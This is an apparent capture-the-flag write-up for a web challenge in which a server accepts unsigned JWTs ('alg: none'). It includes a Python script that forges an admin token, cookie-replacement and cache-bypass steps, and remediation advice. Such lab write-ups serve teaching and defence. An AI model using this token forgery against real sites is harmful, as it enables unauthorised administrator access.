# 02 — Blank Signature

- **Challenge Name:** Blank Signature
- **Security Category:** Web / JWT Security (`alg: none` Signature Bypass & Cache Control)
- **Flag:** `HQ11{REDACTED}`

---

## Objective & Vulnerability Summary

The application presents a dashboard at `/private` that identifies the user as an unprivileged standard account and restricts access to administrative content. Authentication relies on a JSON Web Token (JWT) stored in an `HttpOnly` cookie named `token`.

The backend JWT verification logic suffers from the classic **`alg: none` signature-bypass vulnerability (CWE-347)**: it accepts tokens whose JOSE header specifies `"alg": "none"` and omits the cryptographic signature, trusting attacker-controlled claims such as `"role": "admin"`. Additionally, an overly permissive `Cache-Control: public, max-age=31536000` header on `/private` causes browsers to serve stale cached responses unless cache is explicitly bypassed during re-authentication.

---

## Investigation & Exploitation Methodology

### 1. Inspecting the Session Cookie
Navigating to `/private` displays a standard user greeting. Inspecting browser storage via **Chrome DevTools → Application → Cookies** reveals an `HttpOnly` cookie named `token` containing a standard three-part JWT (`<header>.<payload>.<signature>`).

Decoding the Base64URL-encoded header and payload yields:

```json
// Header
{
  "alg": "HS256",
  "typ": "JWT"
}

// Payload
{
  "username": "cyberpunk",
  "role": "user",
  "iat": 1700000000,
  "exp": 1700000060
}
```

### 2. Forging an Unsigned (`alg: none`) Admin JWT
Because the server fails to enforce an explicit algorithm allowlist (such as requiring `HS256` only), we can downgrade `"alg"` to `"none"`, modify `"role"` to `"admin"`, extend the `exp` timestamp, and leave the signature segment empty while preserving the trailing dot (`.`):

```python
import base64
import json
import time

def b64url(data: dict) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

now = int(time.time())
header = {"alg": "none", "typ": "JWT"}
payload = {
    "username": "cyberpunk",
    "role": "admin",
    "iat": now,
    "exp": now + 3600,
}

forged_jwt = f"{b64url(header)}.{b64url(payload)}."
print(forged_jwt)
```

### 3. Cookie Replacement & Cache Bypass
1. Replace the `token` cookie value in **DevTools → Application → Cookies** with the forged unsigned JWT (`<b64_header>.<b64_payload>.`).
2. Because `/private` responds with `Cache-Control: public, max-age=31536000`, enable **Disable cache** in **DevTools → Network** and trigger a hard reload (`Ctrl+Shift+R`)—or send a fresh `curl` request with the forged cookie.
3. The server parses the unverified `"role": "admin"` claim, elevates the session to administrator, and displays the flag: `HQ11{REDACTED}`.

---

## Remediation & Security Takeaway

1. **Enforce an Explicit Algorithm Allowlist:** Always pass a strict allowlist (e.g., `algorithms=["HS256"]` in PyJWT or `jsonwebtoken`) when verifying JWTs, and explicitly reject `alg: none`.
2. **Never Derive Verification Keys or Algorithms from Untrusted Token Headers:** The server—not the client's JWT header—must dictate which algorithm and key verify the signature.
3. **Disable Caching on Authenticated Pages:** Sensitive or role-dependent endpoints should return `Cache-Control: no-store, private` so neither browsers nor intermediary proxies cache privileged/unprivileged responses.
